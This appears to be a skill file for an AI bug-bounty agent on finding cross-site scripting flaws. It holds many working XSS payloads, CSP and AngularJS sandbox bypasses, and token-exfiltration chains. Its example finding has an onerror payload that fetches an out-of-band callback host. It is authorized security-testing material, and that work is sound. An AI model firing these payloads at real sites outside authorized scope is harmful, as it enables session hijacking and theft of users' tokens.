---
name: hunt-xss
description: "Use when user-controlled input (query params, form fields, headers, SVG uploads, Markdown/wiki renderers, or URL fragments) is reflected, stored, or processed by client-side JS sinks and may execute JavaScript in a browser."
sources: github, hackerone_public
report_count: 29
---

# Hunt XSS — Cross-Site Scripting

## Objective
Identify and prove exploitable Reflected, Stored, Blind, and DOM-based Cross-Site Scripting (XSS) vulnerabilities where attacker-controlled input executes JavaScript in a victim's browser origin.

## When To Use
- **Use when:**
  - User-controlled URL parameters (`?q=`, `?search=`, `?utm_source=`, `?redirect=`, `?callback=`), form fields, HTTP headers (`User-Agent`, `Referer`), or uploaded files (SVG/HTML) appear in HTML, attribute, or JS contexts.
  - Client-side JavaScript reads `location.hash`, `location.search`, `location.href`, or `document.referrer` into DOM sinks (`innerHTML`, `document.write`, `eval`, `setTimeout`, `$.html`).
  - Markdown/diagram pipelines (Banzai, Kramdown, RDoc, Kroki/Mermaid) or legacy AngularJS (`ng-app`) expressions render user input.
- **Do NOT use when:**
  - Input reflects as raw HTML markup *without* any JavaScript execution capability (use `hunt-html-injection` unless escalated to script execution).
  - Hunting non-XSS client-side DOM bugs such as DOM Clobbering, `postMessage` data leaks without script execution, or CSS injection (use `hunt-dom`).

## Workflow Steps

### 1. Context Probing & Marker Discipline
1. **Map all reflection points:** Spider parameters, form fields, headers (`User-Agent`, `Referer`), upload filenames, and API fields rendered in UI.
2. **Use Marker Discipline:** Choose a unique random alphanumeric canary (8+ chars, e.g. `cpmark987abc`, `x4hd2k9pq`) — NEVER `test`, `marker`, `evil`, `javascript`, or `script`. Search the **baseline (no-marker)** response first; if the marker appears naturally, pick another.
3. **Probe sanitizer escaping:** Send `aaa"bbb'ccc<ddd>eee\`fff` and observe HTML, attribute, JS, or URL context escaping.
   ```bash
   curl -sk "https://target.com/search?q=x4hd2k9pq" | grep -i "x4hd2k9pq"
   ```
4. **Use a unique numeric canary in proof payloads** (4+ digits, e.g. `<script>alert(91234)</script>`, `"><img src=x onerror=alert(91234)>`) to distinguish your execution from decoy examples (`alert(1)`).

### 2. Context-Ordered Payloads & Sanitizer/CSP Bypasses
- **Inline script:** `<script>alert(CANARY)</script>`
- **Attribute event:** `" onmouseover="alert(CANARY)`, `" onerror="alert(CANARY)`, `" onload="alert(CANARY)`, `' onmouseover='alert(CANARY)`, `` `onmouseover=alert(CANARY) ``
- **URL/href / redirect context:** `javascript:alert(CANARY)`, `?next=javascript://%0aalert(1)`, `?next=javascript&colon;alert(1)`, `[Click](javascript:alert(document.domain))`
- **HTML5 / filter evasion:** `<svg/onload=alert(1)>`, `<body onpageshow=alert(1)>`, `<input autofocus onfocus=alert(1)>`, `<details open ontoggle=alert(1)>`, `<video src=x onerror=alert(1)>`, `<audio src=x onerror=alert(1)>`, `<ScRiPt>alert(1)</ScRiPt>`, `<svg onload=eval(atob('YWxlcnQoMSk='))>`, `<script>ale\u0072t(1)</script>`
- **mXSS / allowlist tag combos:** `<math><style><img src=x onerror=alert(1)></style></math>`, `<svg><style><img src=x onerror=alert(1)></style></svg>`
- **SVG upload (CSP bypass — `image/svg+xml` often lacks HTML CSP):**
  ```xml
  <svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>
  ```
- **CSP bypasses:** JSONP endpoints on allowlisted CDNs (`*.googleapis.com`, `*.cloudflare.com`), `<base>` tag hijack, `unsafe-inline` / `unsafe-eval`, `<link rel=preload>`.
- **Legacy AngularJS (<1.6) CSTI:** Detect `ng-app`/`angular.js`, probe `{{7*7}}` -> `49` in a real browser, then escape sandbox via `{{constructor.constructor('alert(1)')()}}`, `{{$eval.constructor('alert(1)')()}}`, or quote-free `?PARAM=1&toString().constructor.prototype.charAt=[].join;[1]|orderBy:toString().constructor.fromCharCode(CODES)=1`.
- **DOM / Source grep:**
  ```bash
  grep -rn "innerHTML\|document\.write\|eval(\|setTimeout(\|location\.hash\|location\.search" --include="*.js"
  grep -rn "html_safe\|raw(\|sanitize\|translate" --include="*.erb" --include="*.rb"
  ```

### 3. Crown Jewel Targets & High-Value Chains
Prioritize admin dashboards (`*/admin`, `*/settings`), payment/checkout flows, collaborative wikis/markdown/Kroki renderers, SSO/signin pages, and shared SaaS tenant surfaces:
1. **Reflected XSS + Cache Poisoning (`hunt-cache-poison`):** Poison unkeyed `X-Forwarded-Host` / `X-Original-URL` on cacheable pages (`Cache-Control: public`) to convert reflected into CDN-stored XSS.
2. **Self-XSS + CSRF (`hunt-csrf`):** Mutate victim profile `bio`/`display_name` via CSRF to trigger Self-XSS in victim session -> ATO.
3. **DOM XSS on `/signin` or `/oauth/callback` (`hunt-oauth`):** Read `#access_token=...` from `location.hash` and exfil.
4. **SVG Upload XSS + CSP Bypass (`hunt-file-upload` / `hunt-xxe`):** Same-origin `uploads/*.svg` executes JS with cookie/API access.
5. **postMessage XSS + Origin Check Bypass (`hunt-dom`):** Handler skips `event.origin` validation or uses weak `indexOf`/`endsWith`.
6. **Markdown/Wiki XSS + Privileged Viewer:** Stored XSS executes when admin/support views ticket or wiki -> privilege escalation.

## Verification (System One)
1. **Reflected / DOM XSS:** Confirm **actual JavaScript execution in a real modern browser** (rendered DOM / executed dialog or script action with your unique canary), NOT just substring reflection in `curl`. Reject HTML-encoded (`&lt;script&gt;`, `&#x3C;`) or URL-encoded (`%22onclick%3D`) output and WAF 403/500 rejections. (Chrome removed XSS Auditor in Chrome 78; never blame an "XSS auditor" for failed payloads.)
2. **Blind / Stored XSS (OOB-Or-It-Didn't-Happen Gate):** Require an out-of-band callback to a unique sink-tagged Collaborator subdomain (e.g., `bxss-err-<random>.<collab>.oastify.com`) from a browser User-Agent (not backend HTTP client), plus clean baseline check.
3. **Impact proof:** Demonstrate concrete browser-session capability (e.g., reading non-HttpOnly session/CSRF token or performing an authenticated same-origin XHR) rather than `alert(1)` alone; file standalone non-ATO XSS as Medium, not Critical.
4. **No finding from this skill is reported as confirmed until it also passes the `triage-validation` 7-Question Gate.**

## Boundaries
- **Authorized scope only:** Test only in-scope domains and parameters covered by written authorization.
- **Non-destructive payloads:** Use benign execution proofs (unique canary `alert(91234)`, `console.log`, or read-only OOB beacon). Never exfiltrate real user credentials, deface pages, or perform unauthorized account mutations.
- **No self-XSS submission:** Do not report Self-XSS unless chained with CSRF or cache poisoning into victim execution.

<!-- VULNIX-ADDED: sub-agent mapping -->
## Sub-Agent Mapping
- **recon-agent:** Identifies reflected, stored, and DOM reflection sinks across HTML, attributes, JS strings, `href`, and SVG/PDF contexts using unique random markers.
- **test-agent:** Tests context-matched XSS payloads, CSP bypasses, mXSS, and stored/blind XSS with cookie/session/DOM-action proof.
- **verification-agent:** Runs this skill's `## Verification (System One)` section, then the `triage-validation` 7-Question Gate, before any finding is confirmed.
- **report-agent:** Not applicable — findings flow to `report-writing` (or `redteam-report-template` / `bugcrowd-reporting`) after `verification-agent` confirms them.

## Example Output
```markdown
## Confirmed Finding: Stored XSS in Project Label Color Renderer
- **Type:** Stored Cross-Site Scripting (Sanitizer Mutation / mXSS)
- **Endpoint/Target:** `POST https://app.target.local/projects/42/labels` -> rendered at `GET https://app.target.local/projects/42`
- **Evidence:** Payload `<svg><style><img src=x onerror=fetch('https://bxss-label-91234.collab.local/hit')></style></svg>` persisted unescaped after sanitizer mutation and triggered a browser-UA HTTP callback (`Mozilla/5.0 ...`) when viewed by a second test account, reading the page's CSRF meta token.
- **Severity:** High (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:L/A:N`)
- **Reproduction steps:**
  1. Authenticate as Account A (project member) and submit `POST /projects/42/labels` with `color_name=<svg><style><img src=x onerror=alert(91234)></style></svg>`.
  2. Authenticate as Account B (project admin) in a fresh Chrome session and navigate to `/projects/42`.
  3. Observe JavaScript execution (`91234`) in the `app.target.local` origin.
```
